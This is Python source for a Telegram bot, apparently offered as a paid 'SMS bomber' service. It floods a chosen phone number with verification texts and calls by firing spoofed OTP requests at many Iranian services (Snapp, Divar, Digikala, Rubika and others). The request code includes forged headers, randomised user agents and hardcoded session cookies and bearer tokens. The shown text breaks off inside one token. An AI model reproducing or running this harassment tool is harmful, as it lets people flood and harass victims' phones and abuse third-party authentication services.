import json
import telebot
from telebot.types import InlineKeyboardMarkup, InlineKeyboardButton, ReplyKeyboardMarkup, KeyboardButton
import sqlite3
import threading
import time
import random
from datetime import datetime, timedelta
import requests
from user_agent import generate_user_agent

# ==================== CONFIG ====================
BOT_TOKEN = "your token"
OWNER_ID = 8946692316  # ONLY THIS USER GETS FULL ACCESS
DB_FILE = "bomber_bot.db"

# ==================== FULL BILINGUAL TRANSLATIONS ====================
LANG = {
    "fa": {
        "welcome": "🔥 **به ربات بمب خوش آمدید**\n\n💣 ارسال بمب اس‌ام‌اس به هر شماره\n📦 {sms} API اس‌ام‌اس | {call} API تماس\n👑 فقط مالک دسترسی کامل دارد!\n\n✨ از دکمه‌های شیشه‌ای استفاده کنید:",
        "bomb_now": "🔥 بمب‌زنی",
        "my_status": "📊 وضعیت من",
        "buy_sub": "💎 خرید اشتراک",
        "free_trial": "🎁 نسخه آزمایشی",
        "support": "🛟 پشتیبانی",
        "about": "ℹ️ درباره",
        "about_text": "ℹ️ **درباره ربات بمب**\n\n💣 API اس‌ام‌اس: `{sms}`\n📞 API تماس: `{call}`\n👨‍💻 توسعه‌دهنده: @RootVoid\n⚡ نسخه: 2.0\n\n👑 **فقط مالک دسترسی کامل دارد!**\n\n✨ قابلیت‌ها:\n• رابط کاربری شیشه‌ای\n• سیستم اشتراک\n• نسخه آزمایشی رایگان\n• تیکت پشتیبانی\n• پنل ادمین\n• دو زبانه (فارسی/انگلیسی)",
        "select_lang": "🌐 **زبان خود را انتخاب کنید**",
        "lang_changed": "✅ **زبان به فارسی تغییر کرد!**",
        "access_denied": "❌ **دسترسی ممنوع**\n\nشما دسترسی کامل ندارید!\nفقط مالک ربات می‌تواند بمب‌زنی کند.\nبرای اطلاعات بیشتر با پشتیبانی تماس بگیرید.",
        "owner_only": "👑 **فقط مالک**\n\nاین بخش فقط برای مالک ربات در دسترس است!",
        "choose_attack": "💣 **نوع حمله را انتخاب کنید**\n\nاس‌ام‌اس، تماس یا هر دو:",
        "enter_phone": "📱 **شماره موبایل را وارد کنید**\n\nفرمت: `09123456789`",
        "enter_phone_call": "📱 **شماره موبایل را وارد کنید**\n\nفرمت: `09123456789`\n⚠️ تماس",
        "enter_phone_sms": "📱 **شماره موبایل را وارد کنید**\n\nفرمت: `09123456789`\n⚠️ اس‌ام‌اس",
        "invalid_number": "❌ شماره نامعتبر! از فرمت `09123456789` استفاده کنید.",
        "enter_rounds": "🔢 **چند دور؟**\n\n📱 {phone}\n⚡ نوع: {bomb_type}\n📊 (۱-۱۰۰۰)",
        "invalid_rounds": "❌ عددی بین ۱ تا ۱۰۰۰ وارد کنید.",
        "trial_used": "🎁 نسخه آزمایشی استفاده شد! لذت ببرید!",
        "starting_attack": "💣 **شروع حمله**\n\n📱 {phone}\n🔄 {rounds} دور\n⚡ نوع: {bomb_type}\n⏳ در حال اجرا...",
        "attack_stopped": "⏹️ **حمله متوقف شد**",
        "no_active_attack": "❌ هیچ حمله فعالی نیست.",
        "status_title": "📊 **وضعیت شما**\n\n🆔 شناسه: `{id}`\n👑 دسترسی: {access}\n📦 اشتراک: {status}\n🎁 نسخه آزمایشی: {trial}\n💥 کل درخواست‌ها: {requests}\n⏳ انقضا: `{expires}`",
        "trial_available": "🎁 **نسخه آزمایشی رایگان موجود!**\n\n۵۰ دور رایگان!\nروی '🔥 بمب‌زنی' کلیک کنید.",
        "trial_used_already": "❌ قبلاً از نسخه آزمایشی استفاده کردید.\nلطفاً اشتراک بخرید.",
        "subscription_plans": "💎 **پلن‌های اشتراک**\n\nیک پلن را انتخاب کنید:",
        "sub_activated": "✅ **اشتراک فعال شد!**\n\n📦 {days} روز اضافه شد.\nاز بمباران نامحدود لذت ببرید! 💣",
        "ticket_prompt": "📝 **تیکت پشتیبانی**\n\nمشکل خود را توضیح دهید:",
        "ticket_submitted": "✅ تیکت ثبت شد! پشتیبانی تماس می‌گیرد.",
        "ticket_notify": "🎫 **تیکت جدید**\nکاربر: `{user}`\nپیام: {msg}",
        "stop_attack": "⏹️ توقف حمله",
        "start_attack": "🚀 شروع حمله",
        "call_bomb": "📞 تماس",
        "sms_bomb": "📱 اس‌ام‌اس",
        "back": "🔙 بازگشت",
        "language": "🌐 زبان",
        "english": "🇬🇧 English",
        "persian": "🇮🇷 فارسی",
        "status_active": "✅ فعال",
        "status_expired": "❌ منقضی",
        "trial_available_text": "✅ موجود",
        "trial_used_text": "❌ استفاده شده",
        "owner_access": "👑 دسترسی کامل",
        "user_access": "❌ دسترسی محدود",
        "admin_panel": "⚙️ پنل ادمین",
        "users_list": "👥 کاربران",
        "stats": "📊 آمار",
        "tickets": "🎫 تیکت‌ها",
        "settings": "⚙️ تنظیمات",
        "broadcast": "📢 پیام همگانی",
        "give_sub": "➕ دادن اشتراک",
        "no_tickets": "✅ تیکت باز وجود ندارد",
        "close_ticket": "✅ بستن تیکت",
        "ticket_closed": "✅ تیکت بسته شد",
        "owner_free": "👑 **دسترسی نامحدود مالک**\n\nشما مالک ربات هستید!\nهمه چیز برای شما رایگان و نامحدود است.",
        "owner_bomb": "👑 **حمله مالک**\n\nشما دسترسی نامحدود دارید!",
        "not_owner": "❌ **شما مالک نیستید!**\n\nفقط مالک ربات می‌تواند از این بخش استفاده کند."
    },
    "en": {
        "welcome": "🔥 **Welcome to Bomb Bot**\n\n💣 Send SMS bombs to any number\n📦 {sms} SMS APIs | {call} Call APIs\n👑 Only owner has full access!\n\n✨ Use the glass buttons below:",
        "bomb_now": "🔥 Bomb Now",
        "my_status": "📊 My Status",
        "buy_sub": "💎 Buy Subscription",
        "free_trial": "🎁 Free Trial",
        "support": "🛟 Support",
        "about": "ℹ️ About",
        "about_text": "ℹ️ **About Bomb Bot**\n\n💣 SMS APIs: `{sms}`\n📞 Call APIs: `{call}`\n👨‍💻 Developer: @RootVoid\n⚡ Version: 2.0\n\n👑 **Only owner has full access!**\n\n✨ Features:\n• Glassmorphism UI\n• Subscription system\n• Free trial\n• Support tickets\n• Admin panel\n• Bilingual (Persian/English)",
        "select_lang": "🌐 **Select your language**",
        "lang_changed": "✅ **Language changed to English!**",
        "access_denied": "❌ **Access Denied**\n\nYou don't have full access!\nOnly the bot owner can use bombing.\nContact support for more info.",
        "owner_only": "👑 **Owner Only**\n\nThis section is only for the bot owner!",
        "choose_attack": "💣 **Choose Attack Type**\n\nSelect SMS, Call, or Both:",
        "enter_phone": "📱 **Enter Phone Number**\n\nFormat: `09123456789`",
        "enter_phone_call": "📱 **Enter Phone Number**\n\nFormat: `09123456789`\n⚠️ Call",
        "enter_phone_sms": "📱 **Enter Phone Number**\n\nFormat: `09123456789`\n⚠️ SMS",
        "invalid_number": "❌ Invalid number! Use format: `09123456789`",
        "enter_rounds": "🔢 **How many rounds?**\n\n📱 {phone}\n⚡ Type: {bomb_type}\n📊 (1-1000)",
        "invalid_rounds": "❌ Enter a number between 1-1000",
        "trial_used": "🎁 Free trial used! Enjoy!",
        "starting_attack": "💣 **Starting Attack**\n\n📱 {phone}\n🔄 {rounds} rounds\n⚡ Type: {bomb_type}\n⏳ Running...",
        "attack_stopped": "⏹️ **Attack Stopped**",
        "no_active_attack": "❌ No active attack.",
        "status_title": "📊 **Your Status**\n\n🆔 ID: `{id}`\n👑 Access: {access}\n📦 Subscription: {status}\n🎁 Trial: {trial}\n💥 Total Requests: {requests}\n⏳ Expires: `{expires}`",
        "trial_available": "🎁 **Free Trial Available!**\n\nGet 50 free rounds!\nClick '🔥 Bomb Now' to use it.",
        "trial_used_already": "❌ You've already used your free trial.\nPlease buy a subscription.",
        "subscription_plans": "💎 **Subscription Plans**\n\nChoose a plan:",
        "sub_activated": "✅ **Subscription Activated!**\n\n📦 {days} days added.\nEnjoy unlimited bombing! 💣",
        "ticket_prompt": "📝 **Support Ticket**\n\nDescribe your issue:",
        "ticket_submitted": "✅ Ticket submitted! Support will contact you.",
        "ticket_notify": "🎫 **New Ticket**\nUser: `{user}`\nMessage: {msg}",
        "stop_attack": "⏹️ Stop Attack",
        "start_attack": "🚀 Start Attack",
        "call_bomb": "📞 Call",
        "sms_bomb": "📱 SMS",
        "back": "🔙 Back",
        "language": "🌐 Language",
        "english": "🇬🇧 English",
        "persian": "🇮🇷 فارسی",
        "status_active": "✅ Active",
        "status_expired": "❌ Expired",
        "trial_available_text": "✅ Available",
        "trial_used_text": "❌ Used",
        "owner_access": "👑 Full Access",
        "user_access": "❌ Restricted",
        "admin_panel": "⚙️ Admin Panel",
        "users_list": "👥 Users",
        "stats": "📊 Stats",
        "tickets": "🎫 Tickets",
        "settings": "⚙️ Settings",
        "broadcast": "📢 Broadcast",
        "give_sub": "➕ Give Subscription",
        "no_tickets": "✅ No open tickets",
        "close_ticket": "✅ Close Ticket",
        "ticket_closed": "✅ Ticket closed",
        "owner_free": "👑 **Owner Unlimited Access**\n\nYou are the bot owner!\nEverything is free and unlimited for you.",
        "owner_bomb": "👑 **Owner Attack**\n\nYou have unlimited access!",
        "not_owner": "❌ **You are not the owner!**\n\nOnly the bot owner can use this section."
    }
}

# ==================== DATABASE ====================
conn = sqlite3.connect(DB_FILE, check_same_thread=False)
cursor = conn.cursor()

cursor.execute('''
CREATE TABLE IF NOT EXISTS users (
    user_id INTEGER PRIMARY KEY,
    username TEXT,
    subscription_end TEXT,
    trial_used INTEGER DEFAULT 0,
    total_requests INTEGER DEFAULT 0,
    language TEXT DEFAULT 'fa'
)
''')

try:
    cursor.execute("ALTER TABLE users ADD COLUMN language TEXT DEFAULT 'fa'")
except sqlite3.OperationalError:
    pass

cursor.execute('''
CREATE TABLE IF NOT EXISTS tickets (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    user_id INTEGER,
    message TEXT,
    status TEXT DEFAULT 'open',
    created_at TEXT
)
''')

cursor.execute('''
CREATE TABLE IF NOT EXISTS admin_settings (
    key TEXT PRIMARY KEY,
    value TEXT
)
''')

cursor.execute("INSERT OR IGNORE INTO admin_settings (key, value) VALUES ('free_trial', '1')")
cursor.execute("INSERT OR IGNORE INTO admin_settings (key, value) VALUES ('price_1day', '5000')")
cursor.execute("INSERT OR IGNORE INTO admin_settings (key, value) VALUES ('price_7day', '25000')")
cursor.execute("INSERT OR IGNORE INTO admin_settings (key, value) VALUES ('price_30day', '80000')")
conn.commit()

# ==================== SMS CLASS (SHORTENED - KEEP YOUR FULL METHODS) ====================
class sms:
    def snap(phone):
        try:
            snapH = {"Host": "app.snapp.taxi", "content-length": "29", "x-app-name": "passenger-pwa", "x-app-version": "5.0.0", "app-version": "pwa", "user-agent": generate_user_agent(os="android"), "content-type": "application/json", "accept": "*/*","origin": "https://app.snapp.taxi", "sec-fetch-site": "same-origin", "sec-fetch-mode": "cors", "sec-fetch-dest": "empty", "referer": "https://app.snapp.taxi/login/?redirect_to\u003d%2F", "accept-encoding": "gzip, deflate, br", "accept-language": "fa-IR,fa;q\u003d0.9,en-GB;q\u003d0.8,en;q\u003d0.7,en-US;q\u003d0.6", "cookie": "_gat\u003d1"}
            snapD = {"cellphone": phone}
            requests.post(url="https://app.snapp.taxi/api/api-passenger-oauth/v2/otp", headers=snapH, json=snapD, timeout=5)
            return True
        except:
            return False

    def shad(phone):
        try:
            shadH = {"Host": "shadmessenger12.iranlms.ir", "content-length": "96", "accept": "application/json, text/plain, */*", "user-agent": generate_user_agent(os="android"), "content-type": "text/plain","origin": "https://shadweb.iranlms.ir", "sec-fetch-site": "same-site", "sec-fetch-mode": "cors", "sec-fetch-dest": "empty", "referer": "https://shadweb.iranlms.ir/", "accept-encoding": "gzip, deflate, br", "accept-language": "fa-IR,fa;q\u003d0.9,en-GB;q\u003d0.8,en;q\u003d0.7,en-US;q\u003d0.6"}
            shadD = {"api_version": "3", "method": "sendCode", "data": {"phone_number": phone.split("+")[1], "send_type": "SMS"}}
            requests.post(url="https://shadmessenger12.iranlms.ir/", headers=shadH, json=shadD, timeout=5)
            return True
        except:
            return False

    def tap30(phone):
        try:
            tap30H = {"Host": "tap33.me", "Connection": "keep-alive", "Content-Length": "63", "User-Agent": generate_user_agent(os="android") , "content-type": "application/json", "Accept": "*/*","Origin": "https://app.tapsi.cab", "Sec-Fetch-Site": "cross-site", "Sec-Fetch-Mode": "cors", "Sec-Fetch-Dest": "empty", "Referer": "https://app.tapsi.cab/", "Accept-Encoding": "gzip, deflate, br", "Accept-Language": "fa-IR,fa;q\u003d0.9,en-GB;q\u003d0.8,en;q\u003d0.7,en-US;q\u003d0.6"}
            tap30D = {"credential": {"phoneNumber": "0" + phone.split("+98")[1], "role": "PASSENGER"}}
            requests.post(url="https://tap33.me/api/v2/user",  headers=tap30H, json=tap30D, timeout=5)
            return True
        except:
            return False

    def divar(phone):
        try:
            divarH = {'accept': 'application/json, text/plain, */*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','content-type': 'application/x-www-form-urlencoded','origin': 'https://divar.ir','referer': 'https://divar.ir/','user-agent': generate_user_agent(os="android") ,'x-standard-divar-error': 'true'}
            divarD = {"phone": phone.split("+98")[1]}
            requests.post(url="https://api.divar.ir/v5/auth/authenticate",  headers=divarH, json=divarD, timeout=5)
            return True
        except:
            return False

    def rubika(phone):
        try:
            ruH = {"Host": "messengerg2c4.iranlms.ir", "content-length": "96", "accept": "application/json, text/plain, */*", "user-agent": generate_user_agent(os="android"), "content-type": "text/plain","origin": "https://web.rubika.ir", "sec-fetch-site": "cross-site", "sec-fetch-mode": "cors", "sec-fetch-dest": "empty", "referer": "https://web.rubika.ir/", "accept-encoding": "gzip, deflate, br", "accept-language": "fa-IR,fa;q\u003d0.9,en-GB;q\u003d0.8,en;q\u003d0.7,en-US;q\u003d0.6"}
            ruD = {"api_version": "3", "method": "sendCode", "data": {"phone_number": phone.split("+")[1], "send_type": "SMS"}}
            requests.post(url="https://messengerg2c4.iranlms.ir/", headers=ruH, json=ruD, timeout=5)
            return True
        except:
            return False

    def digikala(phone):
        try:
            rhead = {"user-agent": generate_user_agent()}
            n4 = {"username": "0"+phone.split("+98")[1]}
            requests.post(url="https://api.digikala.com/v1/user/authenticate/", data=n4, headers=rhead, timeout=5)
            return True
        except:
            return False

    def tapsi(phone):
        try:
            rhead = {"user-agent": generate_user_agent()}
            n5 = phone.split("+98")[1]
            requests.post(url=f"https://join.tapsi.ir/smsConfirm?phoneNumber=0{n5}", headers=rhead, timeout=5)
            return True
        except:
            return False

    def alibaba(phone):
        try:
            alibabaH = {"Host": "ws.alibaba.ir", "User-Agent":generate_user_agent(os="win"), "Accept": "application/json, text/plain, */*", "Accept-Language": "en-US,en;q=0.5", "Accept-Encoding": "gzip, deflate, br", "ab-channel": "WEB,PRODUCTION,CSR,WWW.ALIBABA.IR", "ab-alohomora": "MTMxOTIzNTI1MjU2NS4yNTEy", "Content-Type": "application/json;charset=utf-8", "Content-Length": "29", "Origin": "https://www.alibaba.ir", "Connection": "keep-alive", "Referer": "https://www.alibaba.ir/hotel"}
            alibabaD = {"phoneNumber": "0"+phone.split("+98")[1]}
            requests.post(url='https://ws.alibaba.ir/api/v3/account/mobile/otp', headers=alibabaH, json=alibabaD, timeout=5)
            return True
        except:
            return False

    def torob(phone):
        try:
            phone = '0'+phone.split('+98')[1]
            torobH = {'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','cookie': 'abtest=next_pwa; search_session=ofwjiyqqethomevqrgzxvopjtgkgimdc; _gcl_au=1.1.805505755.1639260830; _gid=GA1.2.683761449.1639260830; _gat_UA-105982196-1=1; _ga_CF4KGKM3PG=GS1.1.1639260830.1.0.1639260830.0; _clck=130ifw1|1|ex6|0; _ga=GA1.2.30224238.1639260830','origin': 'https://torob.com','referer': 'https://torob.com/','user-agent': generate_user_agent(os="linux")}
            requests.get(url=f"https://api.torob.com/a/phone/send-pin/?phone_number={phone}", headers=torobH, timeout=5)
            return True
        except:
            return False

    def bama(phone):
        try:
            bamaH = {"Host": "bama.ir", "content-length": "22", "accept": "application/json, text/javascript, */*; q\u003d0.01", "x-requested-with": "XMLHttpRequest", "user-agent": generate_user_agent(os="android"), "csrf-token-bama-header": "CfDJ8N00ikLDmFVBoTe5ae5U4a2G6aNtBFk_sA0DBuQq8RmtGVSLQEq3CXeJmb0ervkK5xY2355oMxH2UDv5oU05FCu56FVkLdgE6RbDs1ojMo90XlbiGYT9XaIKz7YkZg-8vJSuc7f3PR3VKjvuu1fEIOE", "content-type": "application/x-www-form-urlencoded; charset\u003dUTF-8", "origin": "https://bama.ir", "sec-fetch-site": "same-origin", "sec-fetch-mode": "cors", "sec-fetch-dest": "empty", "referer": "https://bama.ir/Signin?ReturnUrl\u003d%2Fprofile", "accept-encoding": "gzip, deflate, br", "accept-language": "fa-IR,fa;q\u003d0.9,en-GB;q\u003d0.8,en;q\u003d0.7,en-US;q\u003d0.6", "cookie": "CSRF-TOKEN-BAMA-COOKIE\u003dCfDJ8N00ikLDmFVBoTe5ae5U4a1o5aOrFp-FIHLs7P3VvLI7yo6xSdyY3sJ5GByfUKfTPuEgfioiGxRQo4G4JzBin1ky5-fvZ1uKkrb_IyaPXs1d0bloIEVe1VahdjTQNJpXQvFyt0tlZnSAZFs4eF3agKg"}
            bamaD = "cellNumber=0"+phone.split("+98")[1]
            requests.post(url="https://bama.ir/signin-checkforcellnumber", headers=bamaH, data=bamaD, timeout=5)
            return True
        except:
            return False

    def sheypoor(phone):
        try:
            sheyporH = {"Host": "www.sheypoor.com", "User-Agent": generate_user_agent(os="win"), "Accept": "*/*", "Accept-Language": "en-US,en;q=0.5", "Accept-Encoding": "gzip, deflate, br", "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8", "X-Requested-With": "XMLHttpRequest", "Content-Length": "62", "Origin": "https://www.sheypoor.com", "Connection": "keep-alive", "Referer": "https://www.sheypoor.com/session","Cookie": "plog=False; _lba=false; AMP_TOKEN=%24NOT_FOUND; ts=46f5e500c49277a72f267de92dd51238; track_id=22f97cea33f34e368e4b3edd23afd391; analytics_campaign={%22source%22:%22google%22%2C%22medium%22:%22organic%22}; analytics_session_token=3f475c6e-f55b-0d29-de67-6cdc46bc6592; analytics_token=3cce634d-040a-baf3-fdd6-552578d672df; yektanet_session_last_activity=8/13/2020; _yngt=0bc37b56-6478-488b-c801-521f101259fd; _lbsa=false; _ga=GA1.2.1464689488.1597346921; _gid=GA1.2.1551213293.1597346921; _gat=1", "TE": "Trailers"}
            sheyporD = {"username": "0"+phone.split("+98")[1]}
            requests.post(url='https://www.sheypoor.com/auth', headers=sheyporH, data=sheyporD, timeout=5)
            return True
        except:
            return False

    def gap(phone):
        try:
            gapH = {"Host": "core.gap.im", "accept": "application/json, text/plain, */*", "x-version": "4.5.7", "accept-language": "fa","user-agent": generate_user_agent(os="android"), "appversion": "web", "origin": "https://web.gap.im", "sec-fetch-site": "same-site", "sec-fetch-mode": "cors", "sec-fetch-dest": "empty", "referer": "https://web.gap.im/", "accept-encoding": "gzip, deflate, br"}
            requests.get(url="https://core.gap.im/v1/user/add.json?mobile=%2B{}".format(phone.split("+")[1]), headers=gapH, timeout=5)
            return True
        except:
            return False

    def snapp(phone):
        try:
            rhead = {"user-agent": generate_user_agent()}
            requests.post('https://api.snapp.ir/api/v1/sms/link', json={"phone": "0"+phone.split("+98")[1]}, headers=rhead, timeout=5)
            return True
        except:
            return False

    def digipay(phone):
        try:
            rhead = {"user-agent": generate_user_agent()}
            requests.post("https://app.mydigipay.com/digipay/api/users/send-sms", json={"cellNumber": "0"+phone.split("+98")[1], "device": {"deviceId": "a16e6255-17c3-431b-b047-3f66d24c286f", "deviceModel": "WEB_BROWSER", "deviceAPI": "WEB_BROWSER", "osName": "WEB"}}, headers=rhead, timeout=5)
            return True
        except:
            return False

    def snappfood(phone):
        try:
            sfoodU = 'https://snappfood.ir/mobile/v2/user/loginMobileWithNoPass?lat=35.774&long=51.418&optionalClient=WEBSITE&client=WEBSITE&deviceType=WEBSITE&appVersion=8.1.0&UDID=39c62f64-3d2d-4954-9033-816098559ae4&locale=fa'
            sfoodH = {'accept': 'application/json, text/plain, */*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','authorization': 'Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsImp0aSI6IjYxZTA5NjE5ZjVmZTNkNmRlOTMwYTQwY2I5NzdlMTBhYWY2Y2MxYWIzYTNhNjYxM2U2YWFmZGNkMzhhOTY0Mzg1NjZkMzIyMGQ3NDU4MTc2In0.eyJhdWQiOiJzbmFwcGZvb2RfcHdhIiwianRpIjoiNjFlMDk2MTlmNWZlM2Q2ZGU5MzBhNDBjYjk3N2UxMGFhZjZjYzFhYjNhM2E2NjEzZTZhYWZkY2QzOGE5NjQzODU2NmQzMjIwZDc0NTgxNzYiLCJpYXQiOjE2MzkzMTQ4NjMsIm5iZiI6MTYzOTMxNDg2MywiZXhwIjoxNjQxOTkzMzgzLCJzdWIiOiIiLCJzY29wZXMiOlsibW9iaWxlX3YyIiwibW9iaWxlX3YxIiwid2VidmlldyJdfQ.aRR7PRnrh-fQEhkG2YnN_AJL3AjGsI2LmWwRufsvnD6enxPGJQXyZFn9MoH3OSBPmgXFMoHmCnbXvxoDA5jeRdmUvy4swLbKZf7mfv2Zg4CEQusIGgBHeqMmI31H2PIhCLPtShg0trGgzs-BUCArzMM6TV7s1P6GKMhSyXXVzxj8duJxdiNTVx5IeO8GAo8hpt6pojbp3q07xhECgK-8-3n8qevV9CRBtIwhkhqrcubgrQk6ot64ksiosVhHhvI-xVm1AW8hArI62VcEv-13AH92e9n30auYYKC961wRU6_FUFzauHqSXlhWBgZo6-uO9gwrLA7g0_91G8Eu98V4cKsVWZaRLRP1-tQE9otJduaSvEF4e88FdgW3A045Bd0I2F5Uri2WEemVyMV8CVT8Kdio6iBwGl8dLQS7SJhK7OYwTp_S7AZ9A4wJJbTuw-rU4_ykM2PlR5tNXwTNpcEdiLdglFsv9c0NOyClMIsAU7t7NcYcxdQ5twSDWPUmKK-k0xZMdeACUclkYYFNPqGSccGX0jpioyET0sMFrHQyeOvHxGPLfMeoTaXUA8LMognQ3oCWCsZHrcaQSJJ7H9WUIf4SYUvRwp-RE4JUxpOXvxgPjk0b1VUYF0dHjf1C-uQ3D7aYEAuzSW0JWyEFhurNpBaeQQhf35HH-SchuWCjafAr8rU0BCNkQJd4aresr7moHos1a_KoeQ2Y1HloPzsjOzRSpK97vApN0naRwK8k9RsoN65URZDbEzTc1b2dpTUR-VJw7lU0v5jT_PvZs7GUnpnv23UrYQIfMKISF9suy6ufb26DdIAr2pLOQ9NKqxb4QwDadFa1gPIpb_QU-8hL6N9533YTvTE8xJJjjwE6IQutNsZ1OdBdrj4APjNczDpb3PFaXtI0CbOKHYIUDsdyEIdF1o9RYrKYj-EP61SA0gzks-qYGJR1jnfQRkwkqoolu2lvDK0PxDXnM4Crd4kJRxVtrsD0P8P-jEvW6PYAmxXPtnsu5zxSMnllNNeOOAijcxG6IyPW-smsHV-6BAdk5w3FXAPe0ZcuDXb0gZseq2-GnqxmNDmRWyHc9TuGhAhWdxaP-aNm6MmoSVJ-G6fLsjXY3KLaRnIhmNfABxqcx0f03g6sBIh_1Rw965_WydlsMVU_K5-AIfsXPSxSmVnIPrN4VasUnp3XbJmnO9lm_rrpdNAM3VK20UPLCpxI7Ymxdl9wboAg8cdPlyBxIcClwtui0RC1FGZ-GpvVzWZDq_Mu6UEbU3bfi9Brr5CJ-0aa8McOK8TJBHCqfLHYOOqAruaLHhNR0fjw-bIzHLKtxGhwkkGp7n_28HtbiZVKqr48rBfbhzanCpSPYGDV4PM1_zrJDUJn4sRitw_Z78Lju3ssjuMae8zAEdHUCHGui_tYMABlPVaZhsB4s-KahT4aTOhzd7ejjoLE9WQUSuQBmMTGFZM0xH0Phyz1vSl7_5IpTHcCwTXUx3s8UvRB-Q3QQBa5O82gtZWTd56R7u0YrCJKVEnsf9a9lZz9Of6R4YdPhwByMvHFfbRLgNkuGzv75dZZf24KmbPTZN4sVCZgxD7oO0sTgh2hEYMSmdHnXvCySXZk_1G52yP8S7IwnEXRq_Hu1aje2dz0FRWYFR8nnmFuRyYSfj1rSy1Vut4ktNUsstlAYn8QmsvNqyn402aikpuG6s0ApOGMuLChv_BDd_tbsLu11-qLv3r5Exza9XJMq4aOFegpPJ5vH75entTpxPa16gmJ80lhlvKux0vnZI-mEDZ8zEI5uXi26zv4taUqLNw5nXQZbi8sxh90nYF1fNAQ-ERHQmoUeqAwL9AuZobvR7pRMmmjZMPeeDPPFrNDyCHYFO_Iu5kClQM_7jzmsLkOvCD68DkwhwftkNvTiA-dDqkkNpY8OB0GI4ynhrAqHN4Y378qbks7q4ifUU1NsSI5xdkHC4fseKMJTnnCYdyfhH14_X46zuAvSIL7DX262VTb6dAIN5KoHkjacc77Z4V7HsncWBysaXqK5yUIkL3JB5AiZlp8nV0_hCjNfA3QsfGQVoMYYeoTIutKF9Hr9r1efOXmTU0URZ-C6LYgzcntKlryroLwVg5jP3s2jQyCTIvs4CitUAyJEC3VyeW_VlSA02uMqxB-pjkipGEKe3KO1diCU7afe0xkd5C4K1NG-kLAbRAhCCtLRVJVSP0a_t84F737B9lub6bs5QcCvxARlfogXerUg9MjMU9qCWLzN9x2MukbsijxzmsGFcw-OBecMETDwoyB_0HrxP95QCwxw_X4rcW60HL45xbv9iC-gsn1qd-FKzO-XSYU0VWprr_z12bl9QOnpMc6OYf74IeJ27zl1nWR_gLo-Wg-WeFDyWcpNjmiHZkHYiDa1c3RgFv2t4ezYP0tsQEzLy-Yx0yB7WI5Z2kd_cSuaX73U9PW7rOCGnCD9cfyxZ27VyiHx8YMKKch6lyNmwPGfMhYqgMMo4NLmKy44taXRKPV20DhIsuNdMPcPUofrrrTsKarxurCX8EwRev4Ox-GcP-ocFtjKq_jkGRnqh4QQrJJh3Unpxm3sHcWhIWkNIcyChdjwnHPqKLb49UbVyJKxkt26E-cuO7_oC7PbMe8YjKFrmr2_igqr9i-YioVy1MdI5TL9sZhS8bMwG2rMozBYqWT9czRIKwabP9dUKpEn-d1nLbdrEeSzXOLYtXutiO57lGpxTDgf3ELp1zIEvTW7SEJBQ', 'content-type': 'application/x-www-form-urlencoded','cookie': 'UUID=39c62f64-3d2d-4954-9033-816098559ae4; location={"id":"","latitude":"-1.000","longitude":"-1.000","mode":"Auto"}; rl_user_id=RudderEncrypt%3AU2FsdGVkX1%2BRQfjyp1DGE7w6o2UXNZHyc7XXXwZB6%2B4%3D; rl_anonymous_id=RudderEncrypt%3AU2FsdGVkX1%2FKNDbZLoR2s9fxetSEbovoXrW2OyagTvcRyyfS%2BiAq3Wo0gtPlB2mt5jezOT0RcCuwOIS0v8tUKw%3D%3D; rl_group_id=RudderEncrypt%3AU2FsdGVkX1%2Bxvj2aS9mFuxvX6rDEMIsAuRecCyMypTk%3D; rl_trait=RudderEncrypt%3AU2FsdGVkX1%2B8so%2F5rMdojUEEuG%2BVwFrtXzXNtpojE10%3D; rl_group_trait=RudderEncrypt%3AU2FsdGVkX1%2FUIoTuPIMvAKRiGcEmnsfog8TvprQ8QJI%3D; rl_page_init_referrer=RudderEncrypt%3AU2FsdGVkX1%2FOaB1OTIgZSuGfv6Ov271AcX0ZKQWg94ey1fyJ%2Fv%2B2H09dia3Z%2BMvi; rl_page_init_referring_domain=RudderEncrypt%3AU2FsdGVkX19W4bPJRR7lbNo2fIWRB3Gk2GDkBYASrB7u755JxTnymjQ4j%2BjxgRx0; jwt-refresh_token=undefined; jwt-token_type=Bearer; jwt-expires_in=2678399; jwt-access_token=eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsImp0aSI6IjYxZTA5NjE5ZjVmZTNkNmRlOTMwYTQwY2I5NzdlMTBhYWY2Y2MxYWIzYTNhNjYxM2U2YWFmZGNkMzhhOTY0Mzg1NjZkMzIyMGQ3NDU4MTc2In0.eyJhdWQiOiJzbmFwcGZvb2RfcHdhIiwianRpIjoiNjFlMDk2MTlmNWZlM2Q2ZGU5MzBhNDBjYjk3N2UxMGFhZjZjYzFhYjNhM2E2NjEzZTZhYWZkY2QzOGE5NjQzODU2NmQzMjIwZDc0NTgxNzYiLCJpYXQiOjE2MzkzMTQ4NjMsIm5iZiI6MTYzOTMxNDg2MywiZXhwIjoxNjQxOTkzMzgzLCJzdWIiOiIiLCJzY29wZXMiOlsibW9iaWxlX3YyIiwibW9iaWxlX3YxIiwid2VidmlldyJdfQ.aRR7PRnrh-fQEhkG2YnN_AJL3AjGsI2LmWwRufsvnD6enxPGJQXyZFn9MoH3OSBPmgXFMoHmCnbXvxoDA5jeRdmUvy4swLbKZf7mfv2Zg4CEQusIGgBHeqMmI31H2PIhCLPtShg0trGgzs-BUCArzMM6TV7s1P6GKMhSyXXVzxj8duJxdiNTVx5IeO8GAo8hpt6pojbp3q07xhECgK-8-3n8qevV9CRBtIwhkhqrcubgrQk6ot64ksiosVhHhvI-xVm1AW8hArI62VcEv-13AH92e9n30auYYKC961wRU6_FUFzauHqSXlhWBgZo6-uO9gwrLA7g0_91G8Eu98V4cKsVWZaRLRP1-tQE9otJduaSvEF4e88FdgW3A045Bd0I2F5Uri2WEemVyMV8CVT8Kdio6iBwGl8dLQS7SJhK7OYwTp_S7AZ9A4wJJbTuw-rU4_ykM2PlR5tNXwTNpcEdiLdglFsv9c0NOyClMIsAU7t7NcYcxdQ5twSDWPUmKK-k0xZMdeACUclkYYFNPqGSccGX0jpioyET0sMFrHQyeOvHxGPLfMeoTaXUA8LMognQ3oCWCsZHrcaQSJJ7H9WUIf4SYUvRwp-RE4JUxpOXvxgPjk0b1VUYF0dHjf1C-uQ3D7aYEAuzSW0JWyEFhurNpBaeQQhf35HH-SchuWCjafAr8rU0BCNkQJd4are